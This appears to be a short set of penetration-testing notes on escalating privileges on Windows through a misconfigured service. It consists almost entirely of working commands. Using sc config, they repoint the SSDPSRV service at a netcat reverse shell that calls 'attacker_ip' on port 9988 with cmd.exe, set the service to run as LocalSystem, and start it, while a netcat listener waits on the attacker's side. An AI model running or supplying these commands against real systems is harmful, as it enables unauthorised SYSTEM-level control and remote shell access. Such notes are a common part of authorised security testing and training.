## Notes
* Already has a low privilege shell.
* Has RW for the service

## Change service config
* sc config SSDPSRV binpath= "C:\Inetpub\wwwroot\nc.exe -nv attacker_ip  9988 -e C:\WINDOWS\System32\cmd.exe"
* sc config SSDPSRV depend= ""
* sc config SSDPSRV obj= ".\LocalSystem" password= ""
* sc qc SSDPSRV 
* sc config SSDPSRV start= auto
* net start SSDPSRV 

## Run nc at attacker pc before starting the service
* nc -nlvp 9988